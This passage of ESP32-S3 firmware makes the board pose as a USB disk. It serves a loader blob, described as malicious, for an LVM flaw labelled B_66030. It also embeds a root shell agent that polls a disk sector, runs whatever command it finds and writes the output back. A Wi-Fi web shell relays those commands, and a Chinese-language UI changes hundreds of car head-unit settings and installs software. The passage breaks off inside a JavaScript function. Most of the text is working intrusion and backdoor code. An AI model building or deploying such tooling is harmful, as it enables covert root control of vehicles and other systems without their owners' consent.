/*
 * ESP32-S3 USB Mass Storage gadget for usblvm2 B_66030 + root command channel.
 *
 * Virtual disk layout (128 MiB):
 *   LBA 0..20      malicious PV blob (loader in sector 0, metadata B_66030)
 *   LBA 256..271   agent shell script (served to the loader)
 *   LBA 512        command sector (served from RAM, written over HTTP /cmd)
 *   LBA 1024..1055 command output (written by root agent, captured into RAM)
 *   LBA 1100       command status (written by root agent, captured into RAM)
 *
 * HTTP (AP lvm-gadget / lvmtest123):
 *   /            telemetry JSON
 *   /events      SCSI event log
 *   /cmd?x=...   set a command (or POST raw body); returns id
 *   /out         status + output of current command
 *   /ui          minimal web shell
 *   /reset       clear telemetry counters
 */

#include <Arduino.h>
#include <stdio.h>
#include <string.h>
#include <freertos/FreeRTOS.h>
#include <freertos/task.h>
#include "USB.h"
#include "USBMSC.h"
#include <WiFi.h>
#include <WebServer.h>
#include <esp_system.h>
#include "usb_blob_cmd.h"
#include "ui_cfg.h"
#include "ui_all.h"

#if defined(ARDUINO_USB_MODE) && (ARDUINO_USB_MODE == 1)
#error "Tools -> USB Mode must be 'USB-OTG (TinyUSB)'; Hardware CDC/JTAG mode cannot run USBMSC."
#endif

static const uint32_t SECTOR_SIZE = 512;
static const uint32_t BLOCK_COUNT = 262144;   // 128 MiB

static const uint32_t AGENT_LBA = 131072;
static const uint32_t AGENT_MAX = 8192;
static const uint32_t CMD_LBA   = 131200;
static const uint32_t OUT_LBA   = 131264;
static const uint32_t OUT_MAX   = 16384;
static const uint32_t STAT_LBA  = 131328;

static const char *AP_SSID = "lvm-gadget";
static const char *AP_PASS = "lvmtest123";

USBMSC MSC;
WebServer server(80);

static const char AGENT_SCRIPT[] = R"AGENT(#!/bin/sh
PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin
export PATH
D="${D:-/dev/sda}"
[ -b "$D" ] || D=/dev/sda
printf X | dd of="$D" bs=512 seek=131400 conv=notrunc,sync,fsync 2>/dev/null
T=""
for d in /run/lvm /run /dev/shm /tmp /root /var/run; do
  [ -d "$d" ] || continue
  ( : > "$d/.lvmt" ) 2>/dev/null || continue
  rm -f "$d/.lvmt" 2>/dev/null
  T="$d"; break
done
[ -n "$T" ] && echo $$ > "$T/.lvmagent.pid" 2>/dev/null
printf A | dd of="$D" bs=512 seek=131408 conv=notrunc,sync,fsync 2>/dev/null
last=""
nl='
'
while true; do
  [ -x /sbin/blockdev ] && /sbin/blockdev --flushbufs "$D" 2>/dev/null
  sec=$(dd if="$D" bs=512 skip=131200 count=1 iflag=direct 2>/dev/null)
  printf 1 | dd of="$D" bs=512 seek=131416 conv=notrunc,sync,fsync 2>/dev/null
  id=${sec%%"$nl"*}
  if [ -n "$id" ] && [ "$id" != "$last" ]; then
    printf 2 | dd of="$D" bs=512 seek=131424 conv=notrunc,sync,fsync 2>/dev/null
    cmd=${sec#*"$nl"}
    if [ -n "$T" ]; then
      /bin/sh -c "$cmd" > "$T/.lvm.out" 2>&1
      rc=$?
      printf 3 | dd of="$D" bs=512 seek=131432 conv=notrunc,sync,fsync 2>/dev/null
      dd if="$T/.lvm.out" of="$D" bs=512 seek=131264 count=32 conv=notrunc,sync,fsync 2>/dev/null
    else
      out=$(/bin/sh -c "$cmd" 2>&1)
      rc=$?
      printf 3 | dd of="$D" bs=512 seek=131432 conv=notrunc,sync,fsync 2>/dev/null
      [ -z "$out" ] || printf '%s' "$out" | dd of="$D" bs=512 seek=131264 count=32 conv=notrunc,sync,fsync 2>/dev/null
    fi
    printf 4 | dd of="$D" bs=512 seek=131440 conv=notrunc,sync,fsync 2>/dev/null
    printf '%s %s\n' "$id" "$rc" | dd of="$D" bs=512 seek=131328 conv=notrunc,sync,fsync 2>/dev/null
    printf 5 | dd of="$D" bs=512 seek=131448 conv=notrunc,sync,fsync 2>/dev/null
    last="$id"
  fi
  sleep 1
done
)AGENT";

static portMUX_TYPE g_mux = portMUX_INITIALIZER_UNLOCKED;

struct Event {
  uint32_t ms;
  uint32_t lba;
  uint32_t len;
  uint16_t off;
  uint8_t  op;    // 'R' read, 'W' write, 'S' start/stop
  uint8_t  arg;
};
static const int EV_MAX = 160;
static Event g_ev[EV_MAX];
static int g_ev_head = 0;
static int g_ev_count = 0;

static uint32_t g_reads = 0;
static uint32_t g_writes = 0;
static uint32_t g_first_read_lba = 0xffffffffu;
static bool g_read_sector0 = false;
static bool g_read_label = false;
static bool g_read_mda = false;
static bool g_read_other = false;
static bool g_startstop = false;

static size_t g_agent_len = 0;
static uint8_t g_cmd_sector[SECTOR_SIZE];
static uint32_t g_cmd_id = 0;
static uint8_t g_out[OUT_MAX];
static volatile uint32_t g_out_len = 0;
static uint8_t g_stat[SECTOR_SIZE];
static volatile uint32_t g_stat_len = 0;
static uint8_t g_out_view[OUT_MAX + 1];
static char g_stat_view[SECTOR_SIZE + 1];

static void push_event_locked(uint8_t op, uint32_t lba, uint32_t len, uint16_t off, uint8_t arg) {
  Event &e = g_ev[g_ev_head];
  e.ms  = (uint32_t)millis();
  e.lba = lba;
  e.len = len;
  e.off = off;
  e.op  = op;
  e.arg = arg;
  g_ev_head = (g_ev_head + 1) % EV_MAX;
  if (g_ev_count < EV_MAX) {
    g_ev_count++;
  }
}

// ------------------------- USB MSC callbacks -------------------------

static int32_t msc_read(uint32_t lba, uint32_t offset, void *buffer, uint32_t bufsize) {
  uint8_t *out = (uint8_t *)buffer;
  uint64_t pos = (uint64_t)lba * SECTOR_SIZE + offset;
  uint64_t end = pos + bufsize;

  memset(out, 0, bufsize);

  if (pos < USB_BLOB_CMD_LEN) {
    uint64_t n = USB_BLOB_CMD_LEN - pos;
    if (n > bufsize) n = bufsize;
    memcpy(out, usb_blob_cmd + (size_t)pos, (size_t)n);
  }

  uint64_t ao = (uint64_t)AGENT_LBA * SECTOR_SIZE;
  if (g_agent_len && pos < ao + g_agent_len && end > ao) {
    uint64_t a = (pos > ao) ? pos : ao;
    uint64_t b = (end < ao + g_agent_len) ? end : (ao + g_agent_len);
    memcpy(out + (size_t)(a - pos), AGENT_SCRIPT + (size_t)(a - ao), (size_t)(b - a));
  }

  uint64_t co = (uint64_t)CMD_LBA * SECTOR_SIZE;
  if (pos < co + sizeof(g_cmd_sector) && end > co) {
    uint64_t a = (pos > co) ? pos : co;
    uint64_t b = (end < co + sizeof(g_cmd_sector)) ? end : (co + sizeof(g_cmd_sector));
    portENTER_CRITICAL(&g_mux);
    memcpy(out + (size_t)(a - pos), g_cmd_sector + (size_t)(a - co), (size_t)(b - a));
    portEXIT_CRITICAL(&g_mux);
  }

  bool s0  = (pos < 1ULL * SECTOR_SIZE) && (end > 0);
  bool lab = (pos < 2ULL * SECTOR_SIZE) && (end > 1ULL * SECTOR_SIZE);
  bool mda = (pos < 21ULL * SECTOR_SIZE) && (end > 8ULL * SECTOR_SIZE);
  bool oth = (end > 21ULL * SECTOR_SIZE);

  portENTER_CRITICAL(&g_mux);
  g_reads++;
  if (g_first_read_lba == 0xffffffffu) {
    g_first_read_lba = lba;
  }
  g_read_sector0 |= s0;
  g_read_label   |= lab;
  g_read_mda     |= mda;
  g_read_other   |= oth;
  push_event_locked('R', lba, bufsize, (uint16_t)offset, 0);
  portEXIT_CRITICAL(&g_mux);

  return (int32_t)bufsize;
}

static int32_t msc_write(uint32_t lba, uint32_t offset, uint8_t *buffer, uint32_t bufsize) {
  uint64_t pos = (uint64_t)lba * SECTOR_SIZE + offset;
  uint64_t end = pos + bufsize;

  portENTER_CRITICAL(&g_mux);
  g_writes++;

  uint64_t oo = (uint64_t)OUT_LBA * SECTOR_SIZE;
  if (pos < oo + OUT_MAX && end > oo) {
    uint64_t a = (pos > oo) ? pos : oo;
    uint64_t b = (end < oo + OUT_MAX) ? end : (oo + OUT_MAX);
    memcpy(g_out + (size_t)(a - oo), buffer + (size_t)(a - pos), (size_t)(b - a));
    if ((uint32_t)(b - oo) > g_out_len) {
      g_out_len = (uint32_t)(b - oo);
    }
  }

  uint64_t so = (uint64_t)STAT_LBA * SECTOR_SIZE;
  if (pos < so + SECTOR_SIZE && end > so) {
    uint64_t a = (pos > so) ? pos : so;
    uint64_t b = (end < so + SECTOR_SIZE) ? end : (so + SECTOR_SIZE);
    memcpy(g_stat + (size_t)(a - so), buffer + (size_t)(a - pos), (size_t)(b - a));
    if ((uint32_t)(b - so) > g_stat_len) {
      g_stat_len = (uint32_t)(b - so);
    }
  }

  push_event_locked('W', lba, bufsize, (uint16_t)offset, 0);
  portEXIT_CRITICAL(&g_mux);

  return (int32_t)bufsize;
}

static bool msc_start_stop(uint8_t power_condition, bool start, bool load_eject) {
  portENTER_CRITICAL(&g_mux);
  g_startstop = true;
  push_event_locked('S', (uint32_t)power_condition, 0, 0,
                    (uint8_t)((start ? 1u : 0u) | (load_eject ? 2u : 0u)));
  portEXIT_CRITICAL(&g_mux);
  return true;
}

// ------------------------- HTTP handlers -------------------------

static void handleRoot() {
  char buf[512];
  uint32_t reads, writes, first_lba, cmd_id, out_len;
  bool s0, lab, mda, oth, ss;

  portENTER_CRITICAL(&g_mux);
  reads = g_reads;
  writes = g_writes;
  first_lba = g_first_read_lba;
  cmd_id = g_cmd_id;
  out_len = g_out_len;
  s0 = g_read_sector0;
  lab = g_read_label;
  mda = g_read_mda;
  oth = g_read_other;
  ss = g_startstop;
  portEXIT_CRITICAL(&g_mux);

  snprintf(buf, sizeof(buf),
           "{\"img\":\"B_66030\",\"reads\":%lu,\"writes\":%lu,\"read_sector0\":%s,"
           "\"read_label\":%s,\"read_mda\":%s,\"read_other\":%s,\"startstop\":%s,"
           "\"first_read_lba\":%lu,\"cmd_id\":%lu,\"out_len\":%lu}",
           (unsigned long)reads, (unsigned long)writes,
           s0 ? "true" : "false", lab ? "true" : "false",
           mda ? "true" : "false", oth ? "true" : "false",
           ss ? "true" : "false",
           (unsigned long)first_lba, (unsigned long)cmd_id, (unsigned long)out_len);
  server.send(200, "application/json", buf);
}

static Event g_snap[EV_MAX];

static void handleEvents() {
  int n, head;
  portENTER_CRITICAL(&g_mux);
  memcpy(g_snap, g_ev, sizeof(g_snap));
  n = g_ev_count;
  head = g_ev_head;
  portEXIT_CRITICAL(&g_mux);

  String out;
  out.reserve((size_t)n * 40 + 16);
  int start = (head - n + EV_MAX) % EV_MAX;
  for (int i = 0; i < n; i++) {
    const Event &e = g_snap[(start + i) % EV_MAX];
    if (e.op == 'S') {
      out += "S ms=";
      out += String(e.ms);
      out += " power=";
      out += String(e.lba);
      out += " start=";
      out += String(e.arg & 1);
      out += " eject=";
      out += String((e.arg >> 1) & 1);
      out += "\n";
    } else {
      out += (char)e.op;
      out += " ms=";
      out += String(e.ms);
      out += " lba=";
      out += String(e.lba);
      out += " off=";
      out += String(e.off);
      out += " len=";
      out += String(e.len);
      out += "\n";
    }
  }
  server.send(200, "text/plain", out);
}

static void handleCmd() {
  String cmd = server.arg("x");
  if (cmd.length() == 0) {
    cmd = server.arg("plain");
  }
  if (cmd.length() == 0) {
    server.send(400, "text/plain", "usage: /cmd?x=CMD or POST body\n");
    return;
  }
  if (cmd.length() > 480) {
    cmd = cmd.substring(0, 480);
  }

  uint32_t id = esp_random();
  if (id == 0) id = 1;

  char idbuf[24];
  int n = snprintf(idbuf, sizeof(idbuf), "%lu\n", (unsigned long)id);

  portENTER_CRITICAL(&g_mux);
  g_cmd_id = id;
  memset(g_cmd_sector, ' ', sizeof(g_cmd_sector));
  int off = 0;
  for (int i = 0; i < n && off < (int)SECTOR_SIZE; i++) {
    g_cmd_sector[off++] = (uint8_t)idbuf[i];
  }
  for (size_t i = 0; i < cmd.length() && off < (int)SECTOR_SIZE; i++) {
    g_cmd_sector[off++] = (uint8_t)cmd[i];
  }
  memset(g_out, 0, sizeof(g_out));
  g_out_len = 0;
  memset(g_stat, 0, sizeof(g_stat));
  g_stat_len = 0;
  portEXIT_CRITICAL(&g_mux);

  char resp[64];
  snprintf(resp, sizeof(resp), "ok id=%lu len=%u\n",
           (unsigned long)id, (unsigned)cmd.length());
  server.send(200, "text/plain", resp);
}

static void handleOut() {
  uint32_t id, olen, slen;
  portENTER_CRITICAL(&g_mux);
  id = g_cmd_id;
  olen = g_out_len;
  if (olen > OUT_MAX) olen = OUT_MAX;
  memcpy(g_out_view, g_out, olen);
  slen = g_stat_len;
  if (slen > SECTOR_SIZE) slen = SECTOR_SIZE;
  memcpy(g_stat_view, g_stat, slen);
  portEXIT_CRITICAL(&g_mux);

  g_out_view[olen] = 0;
  g_stat_view[slen] = 0;

  while (olen > 0 && g_out_view[olen - 1] == 0) olen--;
  g_out_view[olen] = 0;
  while (slen > 0 && g_stat_view[slen - 1] == 0) slen--;
  g_stat_view[slen] = 0;

  unsigned long sid = 0;
  int rc = 0;
  bool done = false;
  if (slen > 0 && sscanf(g_stat_view, "%lu %d", &sid, &rc) == 2 && sid == id) {
    done = true;
  }

  char hdr[160];
  snprintf(hdr, sizeof(hdr), "STATUS=%s\nID=%lu\nRC=%d\nLEN=%u\n---\n",
           done ? "done" : "pending", (unsigned long)id, rc, (unsigned)olen);
  String resp(hdr);
  if (olen > 0) {
    resp += (const char *)g_out_view;
  }
  server.send(200, "text/plain", resp);
}

static const char UI_TOP[] = R"HTML(<!doctype html>
<html lang="zh"><head><meta charset="utf-8"><meta name="viewport" content="width=device-width,initial-scale=1">
<title>lvm agent</title>
<style>
:root{--hh:60px}
*{box-sizing:border-box}
body{font-family:system-ui,-apple-system,"Microsoft YaHei",sans-serif;margin:0;background:#111;color:#ddd;font-size:14px}
header{position:sticky;top:0;background:#161616;border-bottom:1px solid #333;padding:8px 12px;display:flex;gap:8px;align-items:center;flex-wrap:wrap;z-index:5}
header h3{margin:0 8px 0 0;font-size:15px;color:#9cd}
.tabs button{background:#222;color:#bbb;border:1px solid #444;padding:7px 12px;border-radius:6px;cursor:pointer}
.tabs button.on{background:#1f5f8f;color:#fff;border-color:#2d7fb8}
.wrap{padding:12px;max-width:980px;margin:0 auto}
#p0 input{width:calc(100% - 76px);padding:9px;background:#222;color:#eee;border:1px solid #444;border-radius:6px}
#p0 button{padding:9px 14px;border-radius:6px;border:0;background:#2d7fb8;color:#fff}
#p0 button:disabled{opacity:.45}
pre{white-space:pre-wrap;background:#000;padding:10px;min-height:200px;border-radius:6px}
.bar{display:flex;flex-wrap:wrap;gap:8px;margin-bottom:8px}
.bar input,.bar select{flex:1 1 170px;min-width:0;padding:8px;background:#222;color:#eee;border:1px solid #444;border-radius:6px}
.btn{padding:8px 12px;border-radius:6px;border:1px solid #444;background:#2a2a2a;color:#ddd;cursor:pointer;white-space:nowrap}
.btn.pri{background:#1f6f4a;border-color:#2a8f62;color:#fff}
.btn:disabled{opacity:.45}
.st{font-size:12px;color:#fa6;min-height:20px;margin-bottom:8px;white-space:pre-wrap;word-break:break-all}
.meta{display:flex;justify-content:space-between;font-size:12px;color:#888;margin-bottom:6px}
.row{display:flex;flex-wrap:wrap;gap:6px 10px;align-items:center;padding:9px 10px;margin-bottom:6px;background:#1b1b1b;border:1px solid #2c2c2c;border-radius:8px}
.k{font-family:ui-monospace,Consolas,monospace;font-size:12.5px;color:#8fd3ff;word-break:break-all;flex:1 1 100%}
.d{flex:1 1 200px;color:#cfcfcf;font-size:13px}
.m{font-size:11px;color:#8a8a8a;border:1px solid #333;border-radius:4px;padding:1px 5px;white-space:nowrap}
.v{font-family:ui-monospace,Consolas,monospace;font-size:12px;color:#9c9;max-width:100%;word-break:break-all}
.v.un{color:#777}
.ops{display:flex;gap:6px;align-items:center;flex:0 0 auto}
.ops input{width:150px;padding:6px;background:#222;color:#eee;border:1px solid #444;border-radius:5px;font-family:ui-monospace,Consolas,monospace;font-size:12px}
.ops button{padding:6px 10px;font-size:12px}
.b-on{background:#1f6f4a;border-color:#2d9b68;color:#fff}
.b-off{background:#6f2b2b;border-color:#9b3d3d;color:#fff}
.b-sel{outline:2px solid #fff}
.b{flex:1 1 100%;font-size:12px;color:#9a9a9a;line-height:1.5;word-break:break-all}
.b .dv{font-family:ui-monospace,Consolas,monospace;color:#c9b47a}
.b .bv{font-family:ui-monospace,Consolas,monospace;color:#9bb}
.b .bv.un{color:#666}
.b .chg{background:#7a4a12;color:#ffd28a;border:1px solid #a86a1b;border-radius:4px;padding:0 6px;font-size:11px;margin-left:6px;white-space:nowrap}
.row.chg{border-color:#8a6220;background:#1f1a12}
.chk{display:flex;align-items:center;gap:5px;font-size:12.5px;color:#ccc;white-space:nowrap;padding:0 2px;cursor:pointer}
.foot{font-size:11px;color:#777;margin:10px 0 30px;line-height:1.6}
.vsc{position:relative;height:calc(100vh - 235px);max-height:1400px;min-height:320px;overflow-y:auto;border:1px solid #2c2c2c;border-radius:8px;background:#141414;-webkit-overflow-scrolling:touch}
.vscinner{position:relative;width:100%}
#win2{position:absolute;left:0;right:0;top:0}
.arow{position:absolute;left:0;right:0;height:88px;padding:6px 10px;border-bottom:1px solid #262626;overflow:hidden;display:flex;flex-direction:column;justify-content:center;gap:3px}
.arow .ak{font-family:ui-monospace,Consolas,monospace;font-size:12.5px;color:#8fd3ff;white-space:nowrap;overflow:hidden;text-overflow:ellipsis}
.arow .ai{color:#666;margin-right:6px}
.arow .ad{font-size:13px;color:#cfcfcf;white-space:nowrap;overflow:hidden;text-overflow:ellipsis}
.arow .av{font-family:ui-monospace,Consolas,monospace;font-size:12px;color:#9c9;white-space:nowrap;overflow:hidden;text-overflow:ellipsis}
.arow .av .avv.un{color:#777}
.arow .av .avd{color:#8f7d55}
#p1 .bar{position:sticky;top:var(--hh,60px);z-index:4;background:#111;padding:6px 0 8px;margin:0 0 2px;border-bottom:1px solid #2a2a2a}
#p2 .bar{position:sticky;top:var(--hh,60px);z-index:4;background:#111;padding:6px 0 8px;margin:0 0 2px;border-bottom:1px solid #2a2a2a;align-items:center}
#p2 .bar .m{align-self:center}
#p2 .bar input{flex:1 1 170px;min-width:0;padding:8px;background:#222;color:#eee;border:1px solid #444;border-radius:6px}
#p2 .bar select{flex:1 1 120px;min-width:0;padding:8px;background:#222;color:#eee;border:1px solid #444;border-radius:6px}
.empty2{padding:24px 12px;color:#777;text-align:center}
</style></head><body>
<header id="hdr"><h3>lvm agent</h3><div class="tabs"><button id="tb0" class="on" onclick="tab(0)">Shell</button>
<button id="tb1" onclick="tab(1)">配置开关 335</button><button id="tb2" onclick="tab(2)">全部配置 6410</button></div></header>
<div class="wrap">
<div id="p0">
<h4>车机 root 命令（B_66030）</h4>
<input id="sh" placeholder="id; uname -a; ls -la /" autofocus>
<button onclick="shellRun()">run</button>
<pre id="o">ready</pre>
<div class="bar" style="margin-top:12px">
<button class="btn pri" id="pbi" style="padding:9px 14px;border-radius:6px;border:1px solid #2a8f62;background:#1f6f4a;color:#fff;cursor:pointer" onclick="installPlaidBox()">安装 PlaidBox</button>
<button class="btn" id="pbr" style="padding:9px 14px;border-radius:6px;border:1px solid #444;background:#2a2a2a;color:#ddd;cursor:pointer" onclick="pbLog()">刷新安装日志</button>
<span id="pbst" class="st" style="margin:0;flex:1 1 100%"></span>
</div>
<pre id="pblog" style="min-height:100px">PlaidBox 日志：未开始</pre>
</div>
<div id="p1" style="display:none">
<div class="bar">
<input id="q" placeholder="搜索键名 / 中文说明 / 模块" oninput="filt()">
<select id="mf" onchange="filt()"></select>
<button class="btn pri" id="ra" onclick="readAll()">读取全部当前值</button>
<label class="chk"><input type="checkbox" id="oc" onchange="filt()"> 只看已改</label>
<button class="btn" id="rball" onclick="restoreAll()">还原全部已改</button>
</div>
<div class="st" id="st">点击「读取全部当前值」从车机拉取 335 项当前值（约 0.5~1 分钟，可边读边看）；第一次读到的值自动记为初读值并保存在浏览器，之后与初读值不同会标记「已改」，可单项或全部还原</div>
<div class="meta"><span id="cnt"></span><span id="cnt2"></span></div>
<div id="list"></div>
<div class="foot">每项写入：/usr/local/bin/sdv '键名' '值'，随后 ldvs 回读；/cmd 通道单次命令上限 480 字节，写入值过长会被拒绝。命令往返约 1~2 秒/次。默认值来自 TeslaCarManager-Kit catalog.tsv（覆盖 320 项，其中 318 项在可改列表内）；初读值基线保存在本浏览器 localStorage。</div>
</div>
<div id="p2" style="display:none">
<div class="bar">
<input id="q2" placeholder="搜索键名 / 中文说明 / 模块" oninput="a2Filt()">
<select id="mf2" onchange="a2Filt()"></select>
<button class="btn pri" onclick="a2Refresh()">刷新当前 20 条</button>
<span class="m" id="a2info"></span>
</div>
<div class="st" id="st2">仅在本页签可见时读取当前可视窗口 20 条；滑动到新位置会读取新进入窗口的项（已读过的项自动缓存，点「刷新当前 20 条」强制重读）</div>
<div id="sc2" class="vsc"><div id="sp2" class="vscinner"><div id="win2"></div></div></div>
</div>
</div>
<script>
const CFG=)HTML";

static const char UI_BOTTOM[] = R"HTML(;
const N=CFG.length,itemBy={},rowEl={},V={},MISS={},busyK={};
CFG.forEach(x=>{itemBy[x[0]]=x;});
const $=id=>document.getElementById(id);
const sleep=ms=>new Promise(r=>setTimeout(r,ms));
function esc(s){return String(s).replace(/[&<>"]/g,c=>({"&":"&amp;","<":"&lt;",">":"&gt;","\"":"&quot;"}[c]));}
function bytes(s){return new TextEncoder().encode(s).length;}
let q=Promise.resolve();
function enqueue(fn){const p=q.then(fn,fn);q=p.then(()=>{},()=>{});return p;}
function st(s,err){const e=$("st");e.textContent=s;e.style.color=err?"#f77":"#fa6";}
const BKEY="lvm335_base_v1";
let B={};
try{ B=JSON.parse(localStorage.getItem(BKEY)||"{}")||{}; }catch(e){ B={}; }
function saveB(){ try{ localStorage.setItem(BKEY,JSON.stringify(B)); }catch(e){} }
const has=(o,k)=>Object.prototype.hasOwnProperty.call(o,k);
let reading=false,restoring=false;

async function sendCmd(cmd){
 const n=bytes(cmd);
 if(n>480) throw new Error("命令 "+n+" 字节，超过 480 字节上限");
 let r;
 try{ r=await fetch("/cmd",{method:"POST",headers:{"Content-Type":"text/plain"},body:cmd}); }catch(e){ throw new Error("发送失败 "+e); }
 if(!r.ok) throw new Error("HTTP "+r.status);
 const t=await r.text();
 const m=t.match(/ok id=(\d+)/);
 if(!m) throw new Error("命令被拒绝: "+t.trim());
 const id=m[1];
 for(let i=0;i<150;i++){
  await sleep(400);
  let o;
  try{ o=await (await fetch("/out",{cache:"no-store"})).text(); }catch(e){ continue; }
  const h=o.match(/^STATUS=(\w+)\nID=(\d+)\nRC=(-?\d+)\nLEN=(\d+)\n---\n?/);
  if(h && h[1]==="done" && h[2]===id) return {rc:+h[3],out:o.slice(h[0].length)};
 }
 throw new Error("等待车机响应超时");
}

function pick(out,k){
 for(const ln of out.split(/\r?\n/)){
  const i=ln.indexOf(",");
  if(i>0 && ln.slice(0,i).trim()===k) return {ok:true,val:ln.slice(i+1).replace(/\r$/,"")};
 }
 return {ok:false,val:""};
}
function makeBatches(keys){
 const pre="/usr/local/bin/ldvs|grep -E '^(",suf="),'",max=470,base=pre.length+suf.length;
 const out=[];let cur=[];
 for(const k of keys){
  const add=k.length+(cur.length?1:0);
  if(cur.length && base+cur.join("|").length+add>max){out.push(cur);cur=[];}
  cur.push(k);
 }
 if(cur.length) out.push(cur);
 return {pre,suf,bs:out};
}
function valText(k){
 const v=V[k];
 if(v===undefined) return "未读取";
 if(v===null) return "车机无此项";
 if(v==="") return "（空）";
 if(itemBy[k][1]===1){
  const l=v.trim().toLowerCase();
  if(l==="true") return "开 (true)";
  if(l==="false") return "关 (false)";
 }
 return v;
}
function normV(k,v){
 if(v==null) return null;
 const s=String(v).trim();
 return itemBy[k][1]===1?s.toLowerCase():s;
}
function isChanged(k){
 if(!has(B,k)||!has(V,k)||V[k]==null) return false;
 return normV(k,V[k])!==normV(k,B[k]);
}
function updChgCnt(){
 let n=0;for(const x of CFG) if(isChanged(x[0])) n++;
 $("cnt2").textContent="已改 "+n+" 项 · 初读值基线 "+Object.keys(B).length+" 项";
}
function upd(k){
 const r=rowEl[k];if(!r) return;
 const ve=r.querySelector(".v");
 ve.textContent=valText(k);
 ve.className="v"+(V[k]===undefined||V[k]===null?" un":"");
 const bv=r.querySelector(".bv");
 if(has(B,k)){ bv.textContent=B[k]===""?"（空）":B[k]; bv.className="bv"; }
 else { bv.textContent="未记录"; bv.className="bv un"; }
 const chg=isChanged(k);
 r.classList.toggle("chg",chg);
 r.querySelector(".chg").style.display=chg?"":"none";
 const rs=r.querySelector('[data-a="rs"]');
 if(rs) rs.disabled=!chg||!!busyK[k];
 if(itemBy[k][1]===1){
  const l=(V[k]||"").trim().toLowerCase();
  r.querySelector('[data-a="on"]').classList.toggle("b-sel",V[k]!=null && l==="true");
  r.querySelector('[data-a="off"]').classList.toggle("b-sel",V[k]!=null && l==="false");
 }else{
  const inp=r.querySelector('[data-a="in"]');
  if(V[k]!=null && document.activeElement!==inp) inp.value=V[k];
 }
 updChgCnt();
 if($("oc").checked) filt();
}
function build(){
 let mods=[],h="";
 for(const x of CFG) if(mods.indexOf(x[2])<0) mods.push(x[2]);
 mods.sort();
 $("mf").innerHTML='<option value="">全部模块</option>'+mods.map(m=>'<option value="'+esc(m)+'">'+esc(m)+'</option>').join("");
 for(const x of CFG){
  const k=x[0],t=x[1],mo=x[2],d=x[3],df=x[4]||"";
  const ops=t===1
   ?'<button class="btn b-on" data-a="on">开 true</button><button class="btn b-off" data-a="off">关 false</button>'
   :'<input data-a="in" placeholder="新值" spellcheck="false"><button class="btn pri" data-a="set">应用</button>';
  h+='<div class="row" data-k="'+esc(k)+'" data-t="'+t+'"><div class="k">'+esc(k)+'</div>'
    +'<div class="d">'+esc(d)+' <span class="m">'+esc(mo)+'</span></div>'
    +'<div class="v un">未读取</div>'
    +'<div class="b">默认值：<span class="dv">'+esc(df||"—")+'</span>　初读值：<span class="bv un">未记录</span><span class="chg" style="display:none">已改</span></div>'
    +'<div class="ops">'+ops+'<button class="btn" data-a="rd">读</button><button class="btn" data-a="rs" disabled>还原</button></div></div>';
 }
 $("list").innerHTML=h;
 $("list").querySelectorAll(".row").forEach(r=>{rowEl[r.dataset.k]=r;});
 for(const x of CFG) upd(x[0]);
 filt();
}
function filt(){
 const kw=$("q").value.trim().toLowerCase(),mo=$("mf").value,oc=$("oc").checked;let n=0;
 for(const x of CFG){
  const k=x[0],hit=(!mo||x[2]===mo)&&(!oc||isChanged(k))&&(!kw||k.toLowerCase().indexOf(kw)>=0||x[3].toLowerCase().indexOf(kw)>=0||x[2].toLowerCase().indexOf(kw)>=0);
  rowEl[k].style.display=hit?"":"none";
  if(hit) n++;
 }
 $("cnt").textContent="显示 "+n+" / "+N+" 项可改配置";
 updChgCnt();
}
function tab(i){
 curTab=i;
 $("p0").style.display=i===0?"":"none";
 $("p1").style.display=i===1?"":"none";
 $("p2").style.display=i===2?"":"none";
 $("tb0").className=i===0?"on":"";
 $("tb1").className=i===1?"on":"";
 $("tb2").className=i===2?"on":"";
 if(i===1 && !reading && Object.keys(V).length===0) readAll();
 if(i===2) a2Show(); else a2Hide();
}
let curTab=0;
const A=ALLROWS.split("\n").filter(l=>l.length>0).map(l=>{const p=l.split("\t");return {k:p[0],t:+p[1],m:ALLM[+p[2]]||"",d:p[3]||"",df:p[4]||""};});
const AN=A.length,RH=88,WIN=20,AT={0:"只读",1:"开关",2:"改值",3:"锁定"};
const A2={start:0,pump:false,pending:false,cache:{},pos:{},view:[],loading:{}};
function a2MakeIndex(){
 const kw=$("q2").value.trim().toLowerCase(),mo=$("mf2").value;
 const v=[],pos={};
 for(let i=0;i<AN;i++){
  const x=A[i];
  if(mo&&x.m!==mo) continue;
  if(kw&&x.k.toLowerCase().indexOf(kw)<0&&x.d.toLowerCase().indexOf(kw)<0&&x.m.toLowerCase().indexOf(kw)<0) continue;
  pos[x.k]=v.length;v.push(i);
 }
 A2.view=v;A2.pos=pos;
}
function a2Filt(){
 a2MakeIndex();
 $("sc2").scrollTop=0;
 A2.loading={};
 a2Render();
 if(curTab===2){
  a2Set("筛选结果 "+A2.view.length+" 项；仅在本页签刷新当前 20 条…");
  a2Kick();
 }
}
function a2Init(){
 const mods=ALLM.slice().sort();
 $("mf2").innerHTML='<option value="">全部模块</option>'+mods.map(m=>'<option value="'+esc(m)+'">'+esc(m)+'</option>').join("");
 a2MakeIndex();
}
function a2Vis(){
 const out=[],n=A2.view.length;
 for(let p=A2.start;p<A2.start+WIN&&p<n;p++) out.push(A[A2.view[p]]);
 return out;
}
function a2Val(k){
 if(!has(A2.cache,k)) return {t:A2.loading[k]?"读取中…":"未读取",un:true};
 const v=A2.cache[k];
 if(v===null) return {t:"车机无此项",un:true};
 if(v==="") return {t:"（空）",un:false};
 return {t:v,un:false};
}
function a2RowHTML(p){
 const oi=A2.view[p],x=A[oi],v=a2Val(x.k);
 return '<div class="arow" data-i="'+p+'" style="top:'+((p-A2.start)*RH)+'px">'
  +'<div class="ak"><span class="ai">#'+(oi+1)+'</span>'+esc(x.k)+'</div>'
  +'<div class="ad">'+esc(x.d)+' <span class="m">'+esc(x.m)+'</span> <span class="m">'+AT[x.t]+'</span></div>'
  +'<div class="av"><span class="avv'+(v.un?" un":"")+'">'+esc(v.t)+'</span><span class="avd">　默认值：'+esc(x.df||"—")+'</span></div></div>';
}
function a2Info(){
 const n=A2.view.length;let got=0;
 for(let p=A2.start;p<A2.start+WIN&&p<n;p++) if(has(A2.cache,A[A2.view[p]].k)) got++;
 $("a2info").textContent="显示 "+n+" / "+AN+" 项"+(n?" · 第 "+(A2.start+1)+"–"+Math.min(n,A2.start+WIN)+" · 本窗口已读 "+got+"/"+Math.min(WIN,n):"");
}
function a2Render(){
 const sc=$("sc2"),n=A2.view.length;
 const s=n?Math.max(0,Math.min(Math.max(0,n-WIN),Math.floor(sc.scrollTop/RH))):0;
 A2.start=s;
 let h="";
